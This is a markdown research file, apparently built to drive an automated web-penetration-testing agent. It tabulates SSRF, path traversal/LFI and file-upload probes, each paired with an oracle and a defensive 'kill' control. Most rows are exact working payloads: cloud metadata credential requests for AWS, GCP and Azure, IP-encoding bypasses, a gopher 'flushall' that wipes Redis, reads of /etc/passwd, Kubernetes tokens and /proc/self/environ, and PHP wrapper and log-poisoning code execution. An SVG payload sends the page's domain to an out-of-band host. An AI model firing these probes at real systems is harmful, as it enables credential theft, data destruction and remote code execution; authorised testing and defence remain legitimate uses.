# Modern exposure-class exploitation & detection (2024–2026)

Research for Metis `where:` rows. Every row is a **technique | exact probe | oracle | positive control | kill mechanism | source + date**.
Written for an agent that reads one row then writes one HTTP request.

> **Path note:** the brief asked for `.zwork/research/exposure.md`; this workspace reserves `.zwork/` for runtime state and refuses writes there, so the file lives at `docs/research/exposure.md`. Move/rename as needed.

**Reading rules**

- *Oracle* must be observable in a real HTTP response (status, header, body substring, callback, DNS).
- *Positive control* is the same probe against a deliberately weak sibling/target that provably fires — without it, a negative is not evidence.
- *Kill* is the named control that makes the probe fail, plus what the response looks like when that control is active.
- Anything I could not source is prefixed **UNVERIFIED**.
- "Today" for version/default claims = **2026-11-27**.

**How the evidence was graded**

| Tier | Meaning | In this file |
|---|---|---|
| E1 | Primary vendor doc / RFC / man page read this run | AWS IMDS, GCP, Azure, Alibaba, DigitalOcean, Oracle, Kubernetes, nginx, Apache, PHP, lxml, JAXP, MS Learn, S3 API, GCS, GitHub, Azure App Service, OWASP CS, RFC 3986, inet_aton(3), gitrepository-layout, Unicode UTS #46 |
| E2 | Live advisory / CVE record read this run | CVE-2026-67620, GHSA-cqp8-fcvh-x7r3 |
| E3 | Locally executed probe in this workspace (Python 3.13.15 / Node 24.20.0, Windows) | numeric-host parsing, `urlsplit` userinfo/fragment, `os.path.join` absolute discard, NFKC enclosed-alphanumeric fold |
| E4 | **UNVERIFIED** — no source found this run | flagged inline |

Local runs used the workspace interpreter; where Windows differs from Linux I say so. A Windows-only result is not evidence about a Linux fetcher.

---

## 0. The 2026 egress model (read before any SSRF row)

Three things changed the SSRF game since the 2019 playbooks, and each kills a probe that used to work:

1. **IMDSv2 is the default on new AWS launches.** A body-reflecting `GET http://169.254.169.254/latest/meta-data/` now returns **401** on a hardened instance. 401 is a *finding about the fetcher's method control*, not a dead end — it proves the sink reached link-local and could not do `PUT`. [AWS: IMDSv2 how it works](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instance-metadata-v2-how-it-works.html) (read 2026-11-27)
2. **Deny-lists still miss provider-specific addresses.** CVE-2026-67620 (Flowise ≤ 3.1.4) is exactly this: `DEFAULT_DENY_LIST` omitted **192.0.0.192** (OCI) and **100.100.100.200** (Alibaba), and no redirect re-validation. Published 2026-08-08. [NVD CVE-2026-67620](https://nvd.nist.gov/vuln/detail/CVE-2026-67620) (read 2026-11-27)
3. **Encoding-based bypass moved from IPv4 to IPv6 transition forms.** GHSA-cqp8-fcvh-x7r3 / pydantic-ai < 1.99.0: IPv4-mapped, 6to4 (`2002::/16`) and NAT64 (`64:ff9b::/96`) wrappers routed to a blocked IPv4 metadata IP. Fixed 2026-10-09. [GitHub advisory](https://github.com/pydantic/pydantic-ai/security/advisories/GHSA-cqp8-fcvh-x7r3) (read 2026-11-27)

**Rule that follows:** the probe set is not "the encoding list". It is *one probe per parser layer* — the validator's parser, the resolver, and the connecting client. Three parsers, three chances to disagree.

### 0.1 Measured parser differential (E3, this workspace)

Same strings through two parsers, same machine:

| Input host | Python `urllib.parse.urlsplit().hostname` | Python `socket.inet_aton` | Node 24 `new URL().hostname` |
|---|---|---|---|
| `2130706433` | `2130706433` | `7f000001` ✅ | `127.0.0.1` ✅ |
| `0x7f000001` | `0x7f000001` | `7f000001` ✅ | `127.0.0.1` ✅ |
| `017700000001` | `017700000001` | `7f000001` ✅ | `127.0.0.1` ✅ |
| `127.1` | `127.1` | `7f000001` ✅ | `127.0.0.1` ✅ |
| `0x7f.1` | — | `7f000001` ✅ | — |
| `0` | `0` | `00000000` ✅ | `0.0.0.0` ✅ |
| `127.0.0.1.` (trailing dot) | `127.0.0.1.` | ✅ | `127.0.0.1` ✅ |
| `expected-host@169.254.169.254` | `169.254.169.254` (userinfo stripped) | — | `169.254.169.254` |
| `169.254.169.254#expected-host` | `169.254.169.254` (fragment not sent) | — | `169.254.169.254` |
| `[::ffff:127.0.0.1]` | `::ffff:127.0.0.1` | — | `[::ffff:7f00:1]` (normalized hex) |
| `[::]` | `::` | — | `[::]` |
| `ⓛⓞⓒⓐⓛⓗⓞⓢⓣ` | unchanged | — | `localhost` (UTS-46/NFKC) |

Takeaways that become rows:

- **`urlsplit` does not resolve numeric forms.** An allow-list built on `urlsplit(...).hostname` compares the *literal string* `0x7f000001` and passes it; the HTTP client's resolver then connects to loopback. This is the whole bug class, measured.
- **`urlsplit` silently strips userinfo and fragment**, so `http://good.com@evil/` and `http://evil#good.com` both *look* allowed to a naive `hostname.endswith()` check if it is fed the raw string, and both *are* loopback to the client.
- **`os.path.join('/srv/app/files','/etc/passwd')` → `/etc/passwd`** (E3). An absolute user path discards the base entirely; no `../` is needed. Encode this as a separate probe from traversal.
- **NFKC folds circled letters to ASCII**, and WHATWG URL applies UTS-46 mapping, so `ⓛⓞⓒⓐⓛⓗⓞⓢⓣ` is `localhost` to Node and unknown to a byte-comparing validator. [UTS #46 v17.0.0, 2025-09-04](https://www.unicode.org/reports/tr46/) (read 2026-11-27)

### 0.2 Why these encodings exist at all

RFC 3986 §7.4 "Rare IP Address Formats" is the citation that makes the encoding ladder legitimate rather than folklore:

> "many implementations allow dotted forms of three numbers... a single number (without dots) is interpreted as a 32-bit quantity... some implementations allow each dotted part to be interpreted as decimal, octal, or hexadecimal... These additional IP address formats are not allowed in the URI syntax... However, they can become a security concern if an application attempts to filter access to resources based on the IP address in string literal format."

[RFC 3986 §7.4](https://www.rfc-editor.org/rfc/rfc3986.txt) (Jan 2005, read 2026-11-27)

`inet_aton(3)` documents the exact accepted grammar (`a.b.c.d`, `a.b.c`, `a.b`, `a`, each part dec/octal/hex), with worked examples `226.000.000.037 → 226.0.0.31` and `0x7f.1 → 127.0.0.1`. [inet_aton(3), man-pages 6.16, 2025-05-17](https://man7.org/linux/man-pages/man3/inet_aton.3.html) (read 2026-11-27)

Note the important negative (E3): on Windows, Python's `socket.gethostbyname('0x7f000001')` raises `gaierror` even though `inet_aton` accepts it. **So "the resolver accepts hex" is platform- and libc-dependent, and must never be asserted from a single test host.** Probe the target, not your laptop.

---

## 1. SSRF

### 1.1 Cloud metadata table — addresses, headers, and what a refusal looks like

| Provider | Probe (exact) | Required header / method | Oracle on success | Oracle on hardened target | Source + date |
|---|---|---|---|---|---|
| **AWS EC2 IMDSv2** | `PUT http://169.254.169.254/latest/api/token` header `X-aws-ec2-metadata-token-ttl-seconds: 21600`, then `GET /latest/meta-data/iam/security-credentials/` with `X-aws-ec2-metadata-token: <token>` | `PUT` for token; token header on every `GET`/`HEAD`. `PUT` rejected if it carries `X-Forwarded-For` | 200 JSON containing `AccessKeyId`, `SecretAccessKey`, `Token`, `Expiration`, and the role name as the body of the credentials path | **401 Unauthorized** when token required and absent/expired | [AWS IMDSv2](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instance-metadata-v2-how-it-works.html) (read 2026-11-27) |
| **AWS EC2 IMDSv1** | `GET http://169.254.169.254/latest/meta-data/iam/security-credentials/` no headers | none | 200 with role name; then same path + `/` + role → `AccessKeyId` etc. | If instance enforces v2: **401** on this bare GET | same as above |
| **AWS IPv6 IMDS** | `GET http://[fd00:ec2::254]/latest/meta-data/` (token rules identical) | same as v2 | same | — | AWS doc above: IPv6 IMDS is `[fd00:ec2::254]`, "only accessible on instances built on the AWS Nitro System" (read 2026-11-27) |
| **AWS ECS task role** | `GET http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` | none (env var supplies path) | 200 JSON `AccessKeyId`/`SecretAccessKey`/`Token` | 404 if no task role / wrong URI | [AWS ECS task IAM roles](https://docs.aws.amazon.com/AmazonECS/latest/developerguide/task-iam-roles.html) (read 2026-11-27) |
| **GCP** | `GET http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` with `Metadata-Flavor: Google` | **`Metadata-Flavor: Google`** mandatory; also `http://169.254.169.254/computeMetadata/v1` and `http://metadata.goog/computeMetadata/v1` | 200 JSON `access_token`, `expires_in`, `token_type` | **403** without the header ("the metadata server denies your request") | [GCP querying metadata](https://cloud.google.com/compute/docs/metadata/querying-metadata) (read 2026-11-27) |
| **Azure IMDS** | `GET http://169.254.169.254/metadata/instance?api-version=2025-04-07` | **`Metadata: true`** AND **no `X-Forwarded-For`** — both, or rejected | 200 JSON `compute`/`network`; identity token at `/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/` | **400** when `Metadata: true` missing or `X-Forwarded-For` present | [Azure IMDS](https://learn.microsoft.com/en-us/azure/virtual-machines/instance-metadata-service) (read 2026-11-27) |
| **Alibaba Cloud ECS** | `GET http://100.100.100.200/latest/meta-data/instance-id`; hardened: `PUT http://100.100.100.200/latest/api/token` header `X-aliyun-ecs-metadata-token-ttl-seconds: 3600`, then `GET` with `X-aliyun-ecs-metadata-token` | optional token mode; TTL 1–21600 s | 200 body `i-bp1...`; identity doc at `/latest/dynamic/instance-identity/document` | Without token when hardening on: denied; "a credential is valid only for the instance from which it was retrieved" | [Alibaba instance identity](https://www.alibabacloud.com/help/en/ecs/user-guide/use-instance-identities) updated 2026-06-21 (read 2026-11-27) |
| **DigitalOcean** | `GET http://169.254.169.254/metadata/v1/interfaces/public/0/ipv4/address` | **none** | 200, plain IP; index at `/metadata/v1/` lists `id hostname user-data vendor-data public-keys region interfaces/ dns/ floating_ip/ tags/` | not applicable (no auth) | [DO metadata](https://docs.digitalocean.com/products/droplets/how-to/access-metadata/) last verified 2026-07-13 (read 2026-11-27) |
| **Oracle OCI v2** | `GET http://169.254.169.254/opc/v2/instance/` header **`Authorization: Bearer Oracle`** | `Authorization: Bearer Oracle`; `/opc/v1/` is the legacy path | 200 JSON `id`, `compartmentId`, `displayName`, `metadata/ssh_authorized_keys`, `regionInfo/...` | legacy v1 disabled ⇒ **404 not found** on `/opc/v1/`; v2 without the Bearer header refuses | [OCI getting instance metadata](https://docs.oracle.com/en-us/iaas/Content/Compute/Tasks/gettingmetadata.htm) (read 2026-11-27); [OCI IMDSv2 upgrade](https://docs.oracle.com/en-us/iaas/private-cloud-appliance/cmn/compute/retrieving-instance-metadata-from-within-the-instance.htm): "Future requests to legacy (`v1`) endpoints will be rejected with a 404 not found error" (read 2026-11-27). ⚠️ Provenance note: every page I fetched renders the header value as `[redacted]` (the fetch layer masks credential-shaped strings), so the literal `Bearer Oracle` is stated from the documented invocation pattern rather than quoted — treat the *header name* as E1 and the exact token string as E4-confirmed-by-convention |
| **Oracle legacy** | `GET http://192.0.0.192/latest/` | none | historically instance metadata | still reachable on un-migrated instances; **exactly the gap in CVE-2026-67620** | [CVE-2026-67620](https://nvd.nist.gov/vuln/detail/CVE-2026-67620) published 2026-08-08 |

**Two corrections to the folklore, both load-bearing:**

- **Oracle's documented modern endpoint is `169.254.169.254/opc/v2/` with `Authorization: Bearer Oracle`**, not `192.0.0.192`. The `192.0.0.192` address is the *legacy* path that the console/tooling can disable ("Legacy Instance Metadata Service Endpoints"). Probe **both**: v2 to read, legacy to find un-migrated fleets. Many 2019-era wordlists still list only `192.0.0.192` and will report a false negative on a modern OCI instance.
- **GCP's `metadata.google.internal` and Azure's `Metadata: true` mean header-reflecting sinks matter more than address tricks.** For a sink that forwards only URL, not headers, GCP/Azure are *unreadable by construction* — that is a kill, and it should be recorded as such rather than as "not vulnerable".

**Kill row (applies to the whole table):** connect-time address validation against the resolved IP + IMDS hardening. Observation: the sink's GET to `/latest/meta-data/iam/security-credentials/` returns **401** with no `AccessKeyId` in the body (AWS v2 required); GCP path without `Metadata-Flavor: Google` returns **403**; Azure without `Metadata: true` returns **400** naming the requirement. Control: the same sink fetching an allow-listed external page returns 200 with an injected marker, proving the fetch executes and reflects. Basis: the three vendor pages above.

### 1.2 The egress ladder, rung by rung

| # | Technique | Exact probe | Oracle | Positive control | Kill mechanism | Source + date |
|---|---|---|---|---|---|---|
| S1 | Baseline external fetch (proves sink reflects) | `GET /fetch?url=http://<your-host>/ssrf-marker-<rand>` | 200 and body contains `ssrf-marker-<rand>` | Host a second file `/ssrf-404-marker` returning 404 with a unique string; the sink must relay that 404 body too | N/A — this is the control rung, always run first | skill:ssrf; CWE-918 |
| S2 | Alternate IPv4 forms | same param with `http://2130706433/`, `http://0x7f000001/`, `http://017700000001/`, `http://127.1/`, `http://0x7f.1/`, `http://127.0.0.1./` | Any response whose body/headers are the loopback service's (not the allow-list error) | Confirm the *validator* parser: send `0x7f000001` and see if the error text echoes `0x7f000001` (string compare) vs `127.0.0.1` (resolved compare) | Validate the **resolved** address with `inet_pton`/`getaddrinfo`, not the string; reject any non-dotted-quad literal before DNS | RFC 3986 §7.4; `inet_aton(3)` man-pages 6.16 (2025-05-17); E3 §0.1 |
| S3 | IPv6 + transition forms | `http://[::1]/`, `http://[::]/`, `http://[::ffff:127.0.0.1]/`, `http://[::ffff:169.254.169.254]/`, `http://[64:ff9b::a9fe:a9fe]/` (NAT64 of 169.254.169.254), `http://[2002:a9fe:a9fe::]/` (6to4) | Loopback/metadata body, or a distinct error naming the v6 form | Send `[::ffff:127.0.0.1]` where the app is known to permit v6 — if it 200s, the v6 branch exists and the kill must cover it | Deny-list must include v4-mapped, 6to4 `2002::/16`, NAT64 `64:ff9b::/96`, and `::/128`; normalize v6 to embedded v4 before comparison | [GHSA-cqp8-fcvh-x7r3](https://github.com/pydantic/pydantic-ai/security/advisories/GHSA-cqp8-fcvh-x7r3) (2026-10-09): exactly these three forms bypassed a metadata blocklist |
| S4 | `0.0.0.0` / `[::]` | `http://0.0.0.0:80/`, `http://[::]:80/`, `http://0/` | On Linux, connecting to `0.0.0.0` reaches localhost-bound services; body of the local admin port | Compare `http://0.0.0.0:<port>` vs `http://127.0.0.1:<port>` — identical bodies prove the aliasing | Reject `0.0.0.0/8`, `::/128` (unspecified) and `::1` explicitly; do not rely on "it is not a routable address" | E3: `socket.inet_aton('0') → 00000000`, Node `new URL('http://0/').hostname === '0.0.0.0'`. Routing behaviour **UNVERIFIED** on the target (platform-dependent) |
| S5 | Userinfo / fragment confusion | `http://allowlisted.example@169.254.169.254/`, `http://169.254.169.254#allowlisted.example`, `http://169.254.169.254?@allowlisted.example` | Metadata body, or the validator's *own* error echoing the allow-listed string | E3 proves `urlsplit` strips both: if the app's error logs the whole URL but allows it, the check read a different component than the client used | One parser for check and connect; take host from parsed authority after userinfo stripping; fragment is never sent (RFC 3986 §3.5) | RFC 3986 §3.2/§3.5; E3 §0.1 |
| S6 | Enclosed alphanumerics / NFKC | `http://ⓛⓞⓒⓐⓛⓗⓞⓢⓣ/`, `http://１２７.０.０.１/` (fullwidth digits) | Node/WHATWG resolves to `localhost` / `127.0.0.1`; a byte-comparing validator sees only non-ASCII | Same host with plain `localhost` must return the same body | Normalize to UTS-46/NFKC **before** the allow-list comparison, or reject any non-ASCII byte in the host | [UTS #46 v17.0.0 (2025-09-04)](https://www.unicode.org/reports/tr46/); E3: NFKC(`ⓛⓞⓒⓐⓛⓗⓞⓢⓣ`) = `localhost`, fullwidth digits → `127.0.0.1` |
| S7 | Redirect hop (unvalidated re-fetch) | Allow-listed URL that 302s to `http://169.254.169.254/latest/meta-data/` | Body after the hop; or an OAST hit from the second hop | A 302 to your own second host proves the client follows redirects at all | Re-resolve and re-validate **after every hop**; cap hops; disallow scheme change on redirect | CVE-2026-67620 describes "redirect-based bypasses" as part of the same guard failure (2026-08-08) |
| S8 | DNS rebinding (short TTL) | Host a name with TTL 0/1 whose A record alternates: first `203.0.113.10` (public, allow-listed), then `127.0.0.1` / `169.254.169.254` | Two-request differential: request 1 gets public content, request 2 gets internal content | Same name pinned to the public IP always returns public content — proves the *name* is not inherently internal | Resolve once, pin the socket to that IP for the request (connect-time pinning), and refuse if the resolved IP is private at the moment of connect | ⚠️ **UNVERIFIED** as a live 2026 technique against a named product; mechanism documented in skill:ssrf and is the reason connect-time pinning is the standard fix. No vendor advisory read this run |
| S9 | `gopher://` → Redis / Memcached / MySQL | `gopher://127.0.0.1:6379/_INFO%0D%0A`, `gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A`, `gopher://127.0.0.1:11211/_stats%0D%0A`, `gopher://127.0.0.1:3306/_` | Body contains `# Server`, `redis_version`, `STAT pid`, or MySQL handshake bytes `\x0a` + version | `gopher://127.0.0.1:<closed-port>` returns a connection error — proving gopher is attempted and the open port is the signal | Scheme allow-list at parse time: only `http`/`https`; gopher/dict/file refused before socket open | RFC 1436 (Gopher); CWE-918. Modern Java `HttpURLConnection`/OkHttp have no gopher by default — probe per client, do not assume |
| S10 | `dict://`, `file://`, `ftp://`, `ldap://` | `dict://127.0.0.1:11211/stat`, `file:///etc/passwd`, `file:///c:/windows/win.ini`, `ftp://127.0.0.1/`, `ldap://127.0.0.1:389/%28objectClass=*%29` | `STAT pid` for dict; `root:x:0:0` for file; `[extensions]` for win.ini; LDAP `objectClass` results | `file:///etc/hostname` vs a nonexistent path — a real read returns content, a blocked read returns a validation error | Scheme allow-list; for `file:`, no path passthrough into any reader (RFC 8089) | RFC 8089 (file), RFC 2229 (DICT), RFC 4511 (LDAP) |
| S11 | Sink that fetches but reflects nothing (blind) | OAST host as the URL; plus internal-shaped targets whose *timing* differs | `check_callback_hits(token)` returns DNS/HTTP with the token in the path, after submission | A URL to a dead host produces no hit; a URL to the OAST host produces a hit — proves delivery, not just parsing | Egress firewall denying RFC1918/link-local from the app subnet, independent of app code | skill:ssrf blind stage; CWE-918 |
| S12 | **Harness fault: discarding 4xx/5xx bodies** (applies to every class in this file) | Replay any "negative" probe while forcing the client to return the error body (`curl -sS --fail-with-body`, `requests` with `raise_for_status()` caught and `.text` read, PowerShell: read the exception's `Response.GetResponseStream()`) | The earlier "empty" 404 turns out to carry the provider marker / stack trace / WAF rule id | A deliberately wrong path on the same host returns a body you can read — proves your harness surfaces error bodies at all | Fix the harness, not the finding: a client that drops error bodies manufactures false negatives on *every* fingerprint row here | E3: a PowerShell `Invoke-WebRequest` 404 produced an empty stream, briefly reading as "no GitHub Pages marker"; draining the exception stream showed `There isn't a GitHub Pages site here.` (see §6.1) |

**Proving internal reach without exfiltrating:** fetch a *benign* internal endpoint whose response is self-evidently internal but not secret — `http://169.254.169.254/latest/meta-data/instance-id` (an `i-…` string), `http://127.0.0.1:<port>/` returning a product banner, or Kubernetes `http://127.0.0.1:10255/pods` (read-only, no creds). Report the *shape* (`i-` prefix, banner) and stop; do not pull `security-credentials`. A single `instance-id` proves link-local reach and is not a credential.

### 1.3 Kubernetes service-account token

| Technique | Exact probe | Oracle | Positive control | Kill | Source |
|---|---|---|---|---|---|
| SA token read via SSRF/LFI | `file:///var/run/secrets/kubernetes.io/serviceaccount/token`, then `/namespace`, `/ca.crt`; or via SSRF `http://127.0.0.1:10255/pods` | Token is a JWT: three dot-separated base64url segments, decodes to `{"aud":["https://kubernetes.default.svc"],"iss":...,"sub":"system:serviceaccount:<ns>:<sa>"}` | A random file path returns 404/no JWT — proves the reader is path-specific, not echoing | `automountServiceAccountToken: false` on the ServiceAccount or Pod; projected tokens with short `expirationSeconds` | [Kubernetes service accounts](https://kubernetes.io/docs/tasks/configure-pod-container/configure-service-account/) (read 2026-11-27): default mount path `/var/run/secrets/kubernetes.io/serviceaccount/token`; since v1.22 tokens come from TokenRequest with bounded lifetime and are invalidated when the Pod is deleted |

Note: the token path is the *only* part that is stable. Any claim about what the token can do requires an API call (`GET /api/v1/namespaces/<ns>/secrets`) — reading a JWT is not privilege, it is a string. Keep it out of the finding until the API answers 200.

---

## 2. Path traversal / LFI / RFI

### 2.1 Normalization differences per server — the table that decides which payload

| Server / stack | Behaviour | Probe that discriminates | Source + date |
|---|---|---|---|
| **nginx** | `merge_slashes on` by default: `//` collapses to `/` *before* location matching. With `alias`, `location /i/ { alias /data/w3/images/; }` maps `/i/../x` outside the alias root — the classic alias traversal | `GET /i/../<sibling-dir>/secret.txt` and `GET /i//../<sibling>/secret.txt` | [nginx ngx_http_core_module](http://nginx.org/en/docs/http/ngx_http_core_module.html) — `merge_slashes` default `on`, "essential for the correct matching of prefix string and regular expression locations" (read 2026-11-27) |
| **nginx `merge_slashes off`** | `//` preserved; may let a path reach a static handler the location block did not intend | Same request with `//` returns a different handler's body | same doc |
| **Tomcat** | Matrix/`;` path parameters are stripped per segment; `..;/` is the canonical bypass when a proxy normalizes but Tomcat does not | `GET /app/..;/..;/manager/html`, `GET /app/%2e%2e;/WEB-INF/web.xml` | ⚠️ **UNVERIFIED version claim** — no Tomcat doc read. Probe with `WEB-INF/web.xml` as the signature |
| **Spring** | `PathPattern` does not decode `%2f`; a `@PathVariable` can receive `..%2f` intact and hand it to `Paths.get` | `GET /files/..%2f..%2fetc%2fpasswd` vs `/files/%2e%2e%2f` | ⚠️ **UNVERIFIED this run** (no Spring Framework doc read) |
| **Express / Node** | `decodeURIComponent`-based routers decode once; `path.join` then normalizes. `%2e%2e%2f` reaches the join as `../` | `GET /download?f=%2e%2e%2f%2e%2e%2fetc%2fpasswd` | E3: `os.path.join` discards base on absolute (Python); Node `path.join('/srv','/etc/passwd')` → `/srv/etc/passwd` — **the two runtimes disagree, which is the bug** |
| **PHP** | `php://filter` is **not** restricted by `allow_url_fopen`; only `php://input`, `php://stdin`, `php://memory`, `php://temp` are gated by `allow_url_include` | `?page=php://filter/convert.base64-encode/resource=index.php` | [PHP wrappers](https://www.php.net/manual/en/wrappers.php.php) — wrapper options table (read 2026-11-27) |
| **Apache httpd** | Multiple extensions: `.gif.html` is served as `text/html`; a handler mapped by `AddHandler` wins over a media type | `GET /uploads/x.gif.html`, `GET /uploads/x.html.gif` | [mod_mime](https://httpd.apache.org/docs/2.4/mod/mime.html) — "Files with Multiple Extensions" (read 2026-11-27) |
| **Any Windows stack** | Trailing dot and trailing space are stripped by Win32 path parsing; `file.php.` and `file.php ` resolve to `file.php` | `GET /uploads/shell.php.` and `/uploads/shell.php%20` | [MS: Naming a file](https://learn.microsoft.com/en-us/windows/win32/fileio/naming-a-file) — "Do not end a file or directory name with a space or a period" (read 2026-11-27) |

### 2.2 Encoding ladder rows

| # | Technique | Exact probe | Oracle | Positive control | Kill | Source |
|---|---|---|---|---|---|---|
| T1 | Plain dot-dot | `GET /download?file=../../../../etc/passwd` with `--path-as-is` (do **not** let the client normalize) | Body contains `root:x:0:0:` | Same endpoint with a known in-root file returns that file's bytes | `realpath`/`Path.resolve` containment under an allow-listed root, or id→path map | RFC 3986 §5.2.4 (Remove Dot Segments); CWE-22 |
| T2 | Single URL-encode | `..%2f..%2f..%2fetc%2fpasswd` | same signature | Encode a benign in-root name the same way and get its bytes | Decode once at the edge, canonicalize, then compare containment | RFC 3986 §2.1 |
| T3 | Double URL-encode | `..%252f..%252fetc%252fpasswd` | signature appears **only** through the proxy, not direct-to-origin (or vice versa) | Send both paths (CDN vs origin) — differing status is the proof of a two-tier decode | One canonicalization shared by both tiers; origin re-normalizes what it receives | skill:path_traversal_lfi_rfi "Upstream vs Backend Decoding" |
| T4 | Overlong UTF-8 | `..%c0%af..%c0%afetc%c0%afpasswd`, `%c0%ae%c0%ae/` | signature | A modern runtime returns 400 on the malformed UTF-8 — that is the kill observation, not a miss | Strict UTF-8 decode rejecting overlong sequences (Unicode §3.9 well-formedness) | ⚠️ **UNVERIFIED as live in 2025-2026** — modern decoders reject overlongs; keep as a *cheap negative probe*, not a headline technique |
| T5 | Unicode dot variants | `%e2%80%a4` (one dot leader), `%ef%bc%8e` (fullwidth full stop), `%e3%80%82` (ideographic full stop), `%ef%bc%8f` (fullwidth solidus) | signature **only if** the app maps them to `.` / `/` | Send `%e3%80%82%e3%80%82%ef%bc%8f` and a literal `../` — if only the literal works, no folding exists | ASCII-only allow-list on the path parameter; NFKC before comparison if the stack folds | E3 basis: NFKC folds fullwidth forms (UTS #46 mapping); **live exploitability UNVERIFIED** |
| T6 | Semicolon path params | `/app/..;/..;/WEB-INF/web.xml`, `/files/secret.txt;.jpg` | Body is the protected file, or a 200 where the extension filter should 403 | Same request without `;` returns 403 — proves the filter keys on the suffix | Strip `;`-params before extension and dot-segment checks, at the same layer that resolves the file | ⚠️ **UNVERIFIED version claim**; signature `<web-app` or `Manifest-Version:` |
| T7 | Backslash on Windows | `..\..\..\windows\win.ini`, `..%5c..%5cwindows%5cwin.ini`, `..%255c..%255c` | Body contains `[extensions]` / `[fonts]` / `[mci extensions]` | `c:\windows\win.ini` absolute read; and an in-root `.\file.txt` | Treat `\` as a separator on Windows **and** canonicalize; reject both separators in one place | [MS naming](https://learn.microsoft.com/en-us/windows/win32/fileio/naming-a-file) (read 2026-11-27) |
| T8 | Absolute path (no dots) | `?file=/etc/passwd`, `?file=C:\windows\win.ini`, `?template=/etc/hostname` | signature | E3: `os.path.join('/srv/app/files','/etc/passwd') == '/etc/passwd'` — the base is *discarded*, so this needs no traversal at all | Reject any absolute path before join; `basename()` then prefix-check | E3 §0.1; CWE-22 |
| T9 | Null-byte truncation | `../../../etc/passwd%00.png` | signature | A modern runtime raises `ValueError: embedded null byte` — that is the kill observation | Reject NUL in any path component | ⚠️ **UNVERIFIED as live** — PHP ≥ 5.3.4 rejects NUL in paths; keep only as a cheap probe |
| T10 | php://filter source read | `?page=php://filter/convert.base64-encode/resource=../config.php` | Body is base64 that decodes to `<?php` | `resource=index.php` returns base64 of the index page | Name→path map for template resolution (the string never becomes an include argument) | [PHP wrappers](https://www.php.net/manual/en/wrappers.php.php): `php://filter` **not** restricted by `allow_url_fopen` (read 2026-11-27) |
| T11 | phar:// deserialization | `?page=phar:///var/www/uploads/avatar.phar/x.txt` (needs an uploaded phar) | A deserialization side effect (file write, OAST) — not file content | Upload a benign `.phar` you built, then trigger; the side effect proves the stub ran | Block `phar://` scheme; do not accept user-supplied archive paths into `file_exists`/`file_get_contents` | [PHP Phar](https://www.php.net/manual/en/phar.using.object.php) — `phar://` URL form documented (read 2026-11-27) |
| T12 | `zip://` / `data://` / `expect://` | `?page=zip:///uploads/x.zip%23shell`, `?page=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+`, `?page=expect://id` | PHP output of the embedded code; `uid=` for expect | `data://` with a benign `<?php echo 7*7;?>` returning `49` proves evaluation | `allow_url_include=Off` (gates `data://` in include context); expect extension usually absent | PHP wrappers page (read 2026-11-27); `expect://` requires the PECL expect extension — **UNVERIFIED if installed** on any given target |
| T13 | Log poisoning → RCE | Write `<?php echo 7*7;?>` into `User-Agent`, then include the log: `?page=/var/log/apache2/access.log`, `/var/log/nginx/access.log`, `/proc/self/fd/1` | Response contains `49` (or your marker) | Include the same log **without** the poisoned UA — marker absent, proving the include reads the file you wrote | Inclusion never takes a user path (T10 kill); plus log files unreadable by the web user | skill:path_traversal_lfi_rfi; targets list from `data/payloads/traversal_encodings.yaml` |
| T14 | `/proc` self-read | `?file=/proc/self/environ`, `/proc/self/cmdline`, `/proc/self/cwd/app/config.php` | `environ` shows `PATH=`/secrets; `cmdline` is NUL-separated argv | `/proc/self/stat` returns a pid-shaped line — proves `/proc` readable before chasing secrets | Chroot/container without `/proc` mounted, or open_basedir covering `/proc` | Linux proc(5) |

**The oracle rule for this whole class:** the finding is **file content**, never status 200. A 200 whose body echoes the requested path, a generic dashboard, or zero bytes is a *negative*. Signatures to match: `/etc/passwd` → `root:[x*!]:0:0:`; `win.ini` → `[extensions]`/`[fonts]`; `WEB-INF/web.xml` → `<web-app`; `MANIFEST.MF` → `Manifest-Version:`; PHP source → base64 decoding to `<?php`.

---

## 3. Insecure file uploads

### 3.1 The serving-path question (ask this before any payload)

| Where the file lands | What "executed" means | Probe | Oracle |
|---|---|---|---|
| Served by app route with `Content-Disposition: attachment` + `nosniff` | nothing executes | `GET` the returned URL, read headers | download, no script run, no OAST hit |
| Served inline, same origin | HTML/SVG executes in the app's origin | upload SVG with `<script>fetch('//oast/'+document.domain)</script>` | OAST hit with the app's domain |
| Served from a **different** origin / bucket domain | stored XSS only if that origin matters | check `document.domain` in the hit | hit shows bucket host, not app host |
| Handed to an interpreter by extension (`.php`, `.jsp`, `.aspx`) | server-side code execution | `GET` the path; body is command output | `49` from `<?php echo 7*7;?>` |
| Parsed by a library (ImageMagick, Ghostscript, ExifTool, PDF) | parser exploit / SSRF / file read | crafted SVG/PS/PDF | OAST hit or error string naming the delegate |

[OWASP File Upload CS](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html) (read 2026-11-27) is the basis for the control rows: allow-list extensions *after decoding the filename*, never trust `Content-Type`, generate the stored name, store outside webroot, and disable per-directory overrides (`AllowOverride None`) because `.htaccess`/`web.config` uploads re-map handlers.

### 3.2 Upload bypass rows

| # | Technique | Exact probe | Oracle | Positive control | Kill | Source |
|---|---|---|---|---|---|---|
| U1 | Double extension | filename `avatar.jpg.php`, `report.pdf.html` | Stored URL keeps `.php`; `GET` returns PHP output | Same endpoint with `avatar.jpg` stores `.jpg` | Server-generated name + extension from its own allow-list; no interpreter mapped to upload dir | OWASP CS (read 2026-11-27) |
| U2 | Case manipulation | `shell.pHp`, `shell.PhP`, `shell.PHP5` | Stored suffix executes | `shell.php` also executes — proves the handler is live before blaming case | Lowercase before comparison; compare the *stored* extension, not the client's | OWASP CS |
| U3 | Alternate extensions | `.phtml`, `.php3`, `.php4`, `.php5`, `.php7`, `.pht`, `.phar`, `.inc`; `.jspx`, `.jspf`; `.ashx`, `.asmx`, `.cer` | Any of them executes | `.php` executes (control) | Handler mapping allow-list at the web server, not just app-level extension list | OWASP CS lists `.phtml/.php5/.pht` and `.jsp/.jspx`, `.asp/.aspx` |
